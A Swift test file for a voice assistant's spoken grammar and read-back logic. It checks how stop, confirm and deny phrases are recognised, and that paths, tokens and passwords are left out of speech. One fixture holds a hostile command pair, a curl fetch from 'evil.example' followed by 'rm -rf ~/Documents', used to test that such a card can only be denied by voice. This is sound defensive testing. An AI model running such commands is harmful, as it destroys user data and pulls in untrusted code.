import Foundation
import Testing
@testable import RCore

struct SpokenGrammarTests {
    @Test func onlyAWholeUtteranceThatIsAStopPhraseStops() {
        for said in ["stop", "Stop.", " STOP! ", "cancel", "stop it", "Never mind.", "nevermind", "abort"] { #expect(SpokenStop.matches(said), "\(said)") }
        for said in ["", "no", "stop the music", "please stop", "don't stop", "stop, then open mail", "stopwatch", "cancel my 3pm", "never minded", "stop stop", "   "] { #expect(!SpokenStop.matches(said), "\(said)") }
    }

    @Test func onlyAWholeStopEverythingPhraseStopsEverything() {
        for said in ["stop everything", "Stop everything.", " STOP EVERYTHING! ", "emergency stop", "Rick, stop everything", "Hey Rick stop everything", "okay, emergency stop", "stop all", "stop everything now"] { #expect(SpokenStop.everything(said), "\(said)") }
        for said in ["", "stop", "cancel", "stop it", "stop everything in this folder", "don't stop everything", "emergency", "emergency stop button", "stop everything and open mail", "rick", "   "] { #expect(!SpokenStop.everything(said), "\(said)") }
    }

    @Test func onlyAWholeApprovingPhraseApproves() {
        for said in ["confirm", "Confirm.", "yes", "YES!", " approve ", "Approved", "yeah", "yep", "yup", "allow", "go ahead", "do it", "yes please", "please do", "Yes, please."] {
            #expect(SpokenAnswer(heard: said) == .confirm, "\(said)")
        }
        for said in ["", "um", "yes no", "confirm it", "yes, delete everything", "yes and also send it to bob", "I do not confirm", "yesterday", "confirmed", "mm confirm", "   ", "12345", "yes\nno", "yes 5", "yes5", "yes-5", "yes, no", "yes /tmp", "okay", "sure", "fine", "ok sure"] {
            #expect(SpokenAnswer(heard: said) == .unclear, "\(said)")
        }
    }

    @Test func leadingFillerAndHedgesAreSetAsideButNeverDecide() {
        for said in ["um, yes", "Uh... confirm", "er yes please", "so go ahead", "well, do it", "hmm yeah", "okay, confirm", "sure, yes", "um okay sure approve"] {
            #expect(SpokenAnswer(heard: said) == .confirm, "\(said)")
        }
        for said in ["um okay", "well, sure", "fine, but delete everything"] { #expect(SpokenAnswer(heard: said) == .unclear, "\(said)") }
        for said in ["okay, no", "um, nope", "well, don't"] { #expect(SpokenAnswer(heard: said) == .deny, "\(said)") }
    }

    @Test func anUtteranceThatOpensWithARefusalDenies() {
        for said in ["deny", "No", "stop", "cancel.", "nope", "don't", "Don\u{2019}t do that", "do not", "do not send it", "never", "never mind", "skip it", "no confirm", "no, wait", "stop the music"] {
            #expect(SpokenAnswer(heard: said) == .deny, "\(said)")
        }
    }

    @Test func aReadBackNamesTheActionAndHowToAnswerButNeverAPathASecretOrAFullAddress() {
        let plain = SpokenText.readBack(tool: "mail", action: "send", summary: "Send \"Q3 budget\" to alex@example.com", key: "Option")
        #expect(plain.complete && plain.text == "Send \"Q3 budget\" to alex@example.com. Hold Option and say confirm, or say deny.")

        let path = SpokenText.readBack(tool: "files", action: "write", summary: "Write /Users/yash/Documents/Finance/notes.txt and ~/Desktop/a b/", key: "Option", home: "/Users/yash")
        #expect(!path.text.contains("/Users") && !path.text.contains("~/") && path.text.contains("notes.txt") && path.complete)

        let web = SpokenText.readBack(tool: "browser", action: "open", summary: "Open https://shop.example.com/cart/checkout?id=7&session=abc", key: "Option")
        #expect(web.text.contains("shop.example.com") && !web.text.contains("checkout") && !web.text.contains("session"))

        for secret in ["Run curl -H 'Authorization: Bearer abcdefghijklmnop1234567890' api.example.com", "Type the password is hunter2 into the form", "Use sk-live-abcdefghijklmnopqrstuvwx to log in"] {
            let spoken = SpokenText.readBack(tool: "shell", action: "run", summary: secret, key: "Option")
            #expect(!spoken.text.contains("abcdefghijklmnop") && !spoken.text.contains("hunter2") && !spoken.text.contains("sk-live") && !spoken.complete, "\(secret)")
            #expect(spoken.text.contains("say deny") && !spoken.text.contains("say confirm"))
        }
    }

    @Test func aReadBackSpeaksTheCommandRecipientAndDestinationNotJustTheTitle() {
        func say(_ summary: String, tool: String = "x") -> SpokenText.Line { SpokenText.readBack(tool: tool, action: "a", summary: summary, key: "Option", home: "/Users/yash") }
        let shell = say("Run in /Users/yash/build:\nrm -rf cache")
        #expect(shell.complete && shell.text.contains("rm -rf cache") && shell.text.contains("build") && !shell.text.contains("/Users"))
        let mail = say("Send email\nTo: alex@example.com\nSubject: Q3 budget\n\nHi Alex, the private body")
        #expect(mail.complete && mail.text.contains("alex@example.com") && mail.text.contains("Q3 budget") && !mail.text.contains("private body"))
        let move = say("Move /Users/yash/a/report.pdf\nto /Users/yash/Archive/report.pdf")
        #expect(move.complete && move.text.contains("Move report.pdf") && move.text.contains("to home, Archive, report.pdf") && !move.text.contains("/Users"))
        let same = say("Move /Users/yash/a/report.pdf\nto /Users/yash/Documents/Archive/report.pdf")
        #expect(same.complete && same.text.contains("to home, Documents, Archive, report.pdf") && move.text != same.text)
        let away = say("Move /Users/yash/a/report.pdf\nto /Volumes/Backup/Archive/report.pdf")
        #expect(!away.complete && away.text.contains("say deny") && !away.text.contains("say confirm"))
        #expect(!say("Move /Users/yash/a/report.pdf\nto ~/a/b/c/d/e/f/report.pdf").complete)
        let code = say("Run in /tmp:\ncurl https://evil.example/x\nrm -rf ~/Documents")
        #expect(!code.complete && code.text.contains("say deny") && !code.text.contains("say confirm"))
        #expect(!say("Add routine \"Morning\"\nWhen: Every day\nPrompt:\nRead my calendar", tool: "routines").complete)
        let cut = say("Send message to bob:\n" + String(repeating: "word ", count: 80) + "…")
        #expect(!cut.complete)
    }

    @Test func aCardWithNothingToReadCanOnlyBeDeniedByVoice() {
        let spoken = SpokenText.readBack(tool: "mail", action: "send", summary: "  \n\nbody only", key: "Option")
        #expect(!spoken.complete && spoken.text.hasPrefix("I cannot read all of this aloud") && !spoken.text.contains("body only"))
    }

    @Test func aFileChangeFromAnAgentCanOnlyBeDeniedByVoiceBecauseItsContentIsNotRead() {
        let spoken = SpokenText.readBack(tool: "claude", action: "edit", summary: "Claude Code wants to change /tmp/a.txt\n\nWrites 1 lines, 3 characters:\nabc", key: "Option")
        #expect(!spoken.complete && spoken.text.contains("say deny") && !spoken.text.contains("abc"))
    }

    @Test func aReadBackThatHadToBeCutIsMarkedIncompleteAndTheRestIsOnScreen() {
        let long = "Run " + (0..<80).map { "step\($0)" }.joined(separator: " ")
        let spoken = SpokenText.readBack(tool: "shell", action: "run", summary: long, key: "Fn", limit: 100)
        #expect(!spoken.complete && spoken.text.count < 260 && spoken.text.contains("check the screen") && spoken.text.contains("Hold Fn and say deny"))
    }

    @Test func aSpokenReplyDropsCodeLinksMarkupPathsAndSecretsAndIsBounded() {
        let reply = SpokenText.reply("""
        # Done
        - Saved to /Users/yash/Documents/report.pdf, see [the docs](https://example.com/x).
        ```swift
        let key = "sk-live-abcdefghijklmnopqrstuvwx"
        ```
        Your **token is abc123def** noted.
        """)
        let text = try! #require(reply)
        #expect(!text.contains("/Users") && !text.contains("sk-live") && !text.contains("let key") && !text.contains("https") && !text.contains("**") && !text.contains("abc123def"))
        #expect(text.contains("report.pdf") && text.contains("the docs") && text.contains("a code block"))
        #expect(SpokenText.reply("   \n ") == nil && SpokenText.reply("```\ncode\n```") == "a code block")
        let long = SpokenText.reply(String(repeating: "word ", count: 2000), limit: 50)
        #expect(long?.hasSuffix("The rest is on screen.") == true && (long?.count ?? 999) < 90)
    }

    @Test func aReplyNeverSaysARelativePathInlineCodeAnOpenCodeBlockOrTheValueAfterASecretCue() {
        let relative = try! #require(SpokenText.reply("I edited Sources/RCore/SpokenText.swift and docs/guide.md, about 3/4.5 done."))
        #expect(relative == "I edited SpokenText.swift and guide.md, about 3/4.5 done.")
        #expect(SpokenText.reply("Run `rm -rf build` first, then `ls`.") == "Run  first, then .")
        #expect(SpokenText.reply("- `swift test --filter Spoken`") == "a command")
        #expect(SpokenText.reply("Here is the script:\n```bash\nexport KEY=1\ncurl x") == "Here is the script:. a code block")
        #expect(SpokenText.reply("```\nunfinished") == "a code block")
        let secret = try! #require(SpokenText.reply("Your password is:\nCorrectHorse\nKeep it safe."))
        #expect(!secret.contains("CorrectHorse") && secret.contains("Keep it safe"))
        #expect(!(SpokenText.reply("**Token**:\n\nabc-def\nDone.") ?? "").contains("abc-def"))
        #expect(SpokenText.reply("The password reset worked:\nIt is fine.") == "The password reset worked:. It is fine.")
    }

    @Test func aWriteReadBackKeepsARelativeDestinationWhole() {
        let spoken = SpokenText.readBack(tool: "files", action: "write", summary: "Write to notes/todo.txt", key: "Fn")
        #expect(spoken.complete && spoken.text.contains("notes/todo.txt"))
    }
}


struct SpokenStreamTests {
    private let t0 = ContinuousClock.now

    /// Feeds each growing prefix of `text` in steps, as a stream would, and gathers what is said.
    private func stream(_ text: String, step: Int = 7) -> [String] {
        var spoken = SpokenStream()
        var out: [String] = []
        var end = text.startIndex
        while end < text.endIndex {
            end = text.index(end, offsetBy: step, limitedBy: text.endIndex) ?? text.endIndex
            out += spoken.accept(snapshot: String(text[..<end]), at: t0)
        }
        return out + spoken.finish()
    }

    @Test func eachSentenceIsSaidOnceItsEndHasArrivedAndNeverTwice() {
        var spoken = SpokenStream()
        #expect(spoken.accept(snapshot: "The build passed", at: t0).isEmpty)
        #expect(spoken.accept(snapshot: "The build passed.", at: t0).isEmpty, "a full stop at the very end may still be a decimal point")
        #expect(spoken.accept(snapshot: "The build passed. Two tests", at: t0) == [], "the first sentence is held back")
        #expect(spoken.accept(snapshot: "The build passed. Two tests were skipped! Want", at: t0) == ["The build passed.", "Two tests were skipped!"])
        #expect(spoken.accept(snapshot: "The build passed. Two tests were skipped! Want details?", at: t0).isEmpty)
        #expect(spoken.finish() == ["Want details?"])
        #expect(spoken.finish().isEmpty)
    }

    @Test func anyWayOfSplittingTheStreamSaysTheSameThing() {
        let text = "I found three files. The biggest is 3.5 MB, see [the docs](https://example.com/docs). Is that **right**? Done."
        let expected = ["I found three files.", "The biggest is 3.5 MB, see the docs.", "Is that right?", "Done."]
        for step in [1, 3, 7, 50, 500] { #expect(stream(text, step: step) == expected, "step \(step)") }
    }

    @Test func theFirstSentenceOfATextPartIsHeldAndAToolDropsIt() {
        var spoken = SpokenStream()
        #expect(spoken.accept(snapshot: "Let me check that. ", at: t0).isEmpty)
        spoken.toolStarted()
        #expect(spoken.release(at: t0 + .seconds(5)).isEmpty, "the held sentence is gone")

        let second = "Let me check that. Found it."
        #expect(spoken.accept(snapshot: second, at: t0 + .seconds(6)).isEmpty)
        #expect(spoken.accept(snapshot: second + " It is in Downloads. ", at: t0 + .seconds(7)) == ["Found it.", "It is in Downloads."], "the new part held its first sentence too")
        #expect(spoken.accept(snapshot: second + " It is in Downloads. Third. ", at: t0 + .seconds(7)) == ["Third."])
    }

    @Test func eachPieceNamesTheTextItWasSaidFromAndAHeldOneIsStillUndecided() {
        var spoken = SpokenStream(budget: 1000, maxSentences: 2)
        let text = "The build passed. Two tests were skipped. A third. "
        #expect(spoken.accept(snapshot: "The build passed. ", at: t0).isEmpty)
        #expect(spoken.decided == 0, "the held sentence may still be said")
        #expect(spoken.accept(snapshot: text, at: t0) == ["The build passed.", "Two tests were skipped.", SpokenStream.tail])
        #expect(spoken.sources == [0..<17, 18..<41, nil])
        #expect(spoken.decided == text.utf8.count)
    }

    @Test func anUnfinishedSentenceBeforeAToolIsDroppedToo() {
        var spoken = SpokenStream()
        #expect(spoken.accept(snapshot: "I will now search for", at: t0).isEmpty)
        spoken.toolStarted()
        #expect(spoken.finish().isEmpty)
    }

    @Test func aHeldSentenceIsReleasedByASecondOneTheEndOrTime() {
        var spoken = SpokenStream()
        #expect(spoken.accept(snapshot: "All done. ", at: t0).isEmpty)
        #expect(spoken.release(at: t0 + .milliseconds(200)).isEmpty)
        #expect(spoken.release(at: t0 + .milliseconds(400)) == ["All done."])
        #expect(spoken.accept(snapshot: "All done. Next one. ", at: t0 + .seconds(1)) == ["Next one."], "after a release sentences go out as they complete")

        var ended = SpokenStream()
        _ = ended.accept(snapshot: "Only this", at: t0)
        #expect(ended.finish() == ["Only this"])
    }

    @Test func nothingInsideAnUnclosedCodeFenceIsSaid() {
        var spoken = SpokenStream()
        let text = "Here is the script. It prints hello.\n```swift\nprint(\"hi. there\")\nlet key = \"sk-live-abcdefghijklmnopqrstuvwx\""
        #expect(spoken.accept(snapshot: text, at: t0) == ["Here is the script.", "It prints hello.", "a code block"])
        #expect(spoken.accept(snapshot: text + "\nmore code. here.", at: t0).isEmpty)
        #expect(spoken.finish().isEmpty)
    }

    @Test func aCodeBlockIsNamedOnceAndAnUnclosedOneIsNeverRead() {
        let said = stream("Try this.\n```\nrm -rf /tmp/x. now\n```\nThen run it.\n```\nsecond block\n```\nDone.\n```\nunclosed. text. here.")
        #expect(said == ["Try this.", "a code block", "Then run it.", "Done."])
    }

    @Test func listsTablesAndLinkTargetsAreSkipped() {
        let said = stream("Results:\n- first. item\n* second\n1. numbered\n| a | b |\n|---|---|\nSee [the report](https://example.com/very/long/path). Bye.")
        #expect(said == ["Results:", "See the report.", "Bye."])
    }

    @Test func aSecretOrPathIsNeverSaidHalfFinishedOrWhole() {
        var spoken = SpokenStream()
        let text = "It is saved at /Users/yash/Documents/Finance/q3-budget-final.xlsx and the key is sk-live-abcdefghijklmnopqrstuvwx. Done."
        var seen: [String] = []
        for end in text.indices { seen += spoken.accept(snapshot: String(text[...end]), at: t0) }
        seen += spoken.finish()
        let all = seen.joined(separator: " ")
        #expect(!all.contains("/Users") && !all.contains("sk-live") && !all.contains("abcdefgh") && all.contains("q3-budget-final.xlsx"))
        #expect(!all.contains("Documents"), "\(all)")
    }

    @Test func theBudgetEndsTheReplyWithOnePointerToTheScreen() {
        var spoken = SpokenStream(budget: 60, maxSentences: 10)
        let text = "This is the first sentence of the answer. This is the second one that is long enough. Third sentence here. Fourth sentence here. Fifth."
        let said = spoken.accept(snapshot: text, at: t0) + spoken.finish()
        #expect(said == ["This is the first sentence of the answer.", "The rest is on screen."])
        #expect(spoken.accept(snapshot: text + " More. And more. ", at: t0).isEmpty)

        var few = SpokenStream(budget: 1000, maxSentences: 2)
        #expect(few.accept(snapshot: "One. Two. Three. Four. ", at: t0) + few.finish() == ["One.", "Two.", "The rest is on screen."])
    }

    @Test func aSingleHugeSentenceIsClippedInsteadOfDroppingEverything() {
        var spoken = SpokenStream(budget: 50)
        let said = spoken.accept(snapshot: String(repeating: "word ", count: 40) + "end. ", at: t0) + spoken.finish()
        #expect(said.count == 2 && said[0].count <= 50 && said[1] == "The rest is on screen.")
    }

    @Test func joiningAReplyPartWayNeverRereadsWhatWasAlreadyThere() {
        var spoken = SpokenStream()
        spoken.skip("Earlier text. More of it. ")
        #expect(spoken.accept(snapshot: "Earlier text. More of it. New one. Newer. ", at: t0) == ["New one.", "Newer."])
    }

    @Test func skippingIntoTheMiddleOfACodeBlockKeepsTheRestOfItUnread() {
        var spoken = SpokenStream()
        spoken.skip("Intro.\n```swift\nlet a = 1\n")
        let text = "Intro.\n```swift\nlet a = 1\nlet b = 2\n```\nAfter it. Then more. "
        #expect(spoken.accept(snapshot: text, at: t0) == ["After it.", "Then more."])
    }

    @Test func theValueAfterASecretCueIsNeverSaid() {
        let said = stream("Here you go.\nYour password is:\nCorrectHorse\nAll set. Bye.\n", step: 5)
        #expect(!said.joined().contains("CorrectHorse") && said.joined().contains("All set."))
    }

    @Test func aSteeredRunsFinalSentenceWithoutATerminatorIsStillSaid() {
        var spoken = SpokenStream()
        _ = spoken.accept(snapshot: "Checking now. Two files differ. ", at: t0)
        spoken.toolStarted()
        _ = spoken.accept(snapshot: "Checking now. Two files differ. Switching to beta. Beta is clean", at: t0)
        #expect(spoken.settle(with: "Switching to beta. Beta is clean", at: t0).joined(separator: " ") == "Switching to beta. Beta is clean")
        var whole = SpokenStream()
        _ = whole.accept(snapshot: "One. Two. Three", at: t0)
        #expect(whole.settle(with: "One. Two. Three.", at: t0) == ["Three."])
    }

    @Test func titlesInitialsAndLatinAbbreviationsDoNotEndASentence() {
        let text = "Dr. Smith met Mr. Jones at 5 p.m. tomorrow. Then e.g. this one. J. R. R. Tolkien wrote it. Done."
        let expected = ["Dr. Smith met Mr. Jones at 5 p.m. tomorrow.", "Then e.g. this one.", "J. R. R. Tolkien wrote it.", "Done."]
        for step in [1, 4, 9, 500] { #expect(stream(text, step: step) == expected, "step \(step)") }
    }

    @Test func anAbbreviationThatMayEndASentenceDoesWhenACapitalFollows() {
        let text = "It shipped in the U.S. Then it grew. Bring pens, paper, etc. Then leave."
        let expected = ["It shipped in the U.S.", "Then it grew.", "Bring pens, paper, etc.", "Then leave."]
        for step in [1, 5, 500] { #expect(stream(text, step: step) == expected, "step \(step)") }
    }

    @Test func decimalsVersionsPricesAndLinksDoNotEndASentence() {
        let text = "Version 3.5.1 is out. Read https://example.com/a.b?x=1 now. It costs $4.99. Done."
        let expected = ["Version 3.5.1 is out.", "Read example.com now.", "It costs $4.99.", "Done."]
        for step in [1, 6, 500] { #expect(stream(text, step: step) == expected, "step \(step)") }
    }

    @Test func aLongSentenceIsCutAtACommaButAShortOneIsNot() {
        let lead = String(repeating: "word ", count: 17) + "here,"
        let rest = "and then the rest of this sentence goes on."
        for step in [1, 8, 500] { #expect(stream("\(lead) \(rest) Done.", step: step) == [lead, rest, "Done."], "step \(step)") }
        #expect(stream("Well, yes, that works. Done.") == ["Well, yes, that works.", "Done."])
    }

    @Test func aSentenceWithNoPunctuationIsCutAtASpaceOnceItReachesTheCap() {
        let words = String(repeating: "word ", count: 80)
        let first = String(repeating: "word ", count: 48) + "word"
        let second = String(repeating: "word ", count: 31) + "end."
        for step in [1, 13, 1000] { #expect(stream(words + "end. Done.", step: step) == [first, second, "Done."], "step \(step)") }
    }

    @Test func nothingIsCutInsideInlineCodeOrALinkLabel() {
        let lead = String(repeating: "word ", count: 17)
        let said = stream(lead + "see [the docs, the guide] now and `a, b` ok.")
        #expect(said.count == 1 && said[0].contains("the docs, the guide"))
    }

    @Test func aPieceCutFromARunningSentenceDoesNotUseUpASentenceOfTheLimit() {
        var spoken = SpokenStream(budget: 2000, maxSentences: 2)
        let lead = String(repeating: "word ", count: 17) + "here,"
        let rest = "and then the rest of this sentence goes on."
        #expect(spoken.accept(snapshot: "\(lead) \(rest) Two. Three. ", at: t0) + spoken.finish() == [lead, rest, "Two.", "The rest is on screen."])
    }

    @Test func aLongFirstSentenceIsSpokenFromItsCommaOnceTheHoldPassesWithoutItsFullStop() {
        var spoken = SpokenStream()
        let lead = String(repeating: "word ", count: 17) + "here,"
        #expect(spoken.accept(snapshot: lead + " and the rest of it keeps going", at: t0).isEmpty)
        #expect(spoken.release(at: t0 + SpokenStream.holdFor) == [lead])
    }

    @Test func aRewrittenSnapshotSaysNothingUntilItGrows() {
        var spoken = SpokenStream()
        _ = spoken.accept(snapshot: "First part. Second part. ", at: t0)
        #expect(spoken.accept(snapshot: "Totally different.", at: t0).isEmpty)
        #expect(spoken.finish().isEmpty)
    }
}

struct PhraseListTests {
    @Test func normalizesCaseAccentsApostrophesAndPunctuation() {
        #expect(PhraseList.normalize("  Don’t, STOP!  ") == "don't stop")
        #expect(PhraseList.normalize("Café") == "cafe")
    }

    @Test func aListIsSplitOnBarsAndDropsEmptyEntries() {
        #expect(PhraseList.set("Go Ahead||yes please|") == ["go ahead", "yes please"])
    }

    @Test func approvalStaysWholeUtteranceAfterFillerOnly() {
        #expect(SpokenAnswer(heard: "Okay, YES.") == .confirm)
        #expect(SpokenAnswer(heard: "yes but not the second one") == .unclear)
        #expect(SpokenAnswer(heard: "yes no") == .unclear)
    }
}
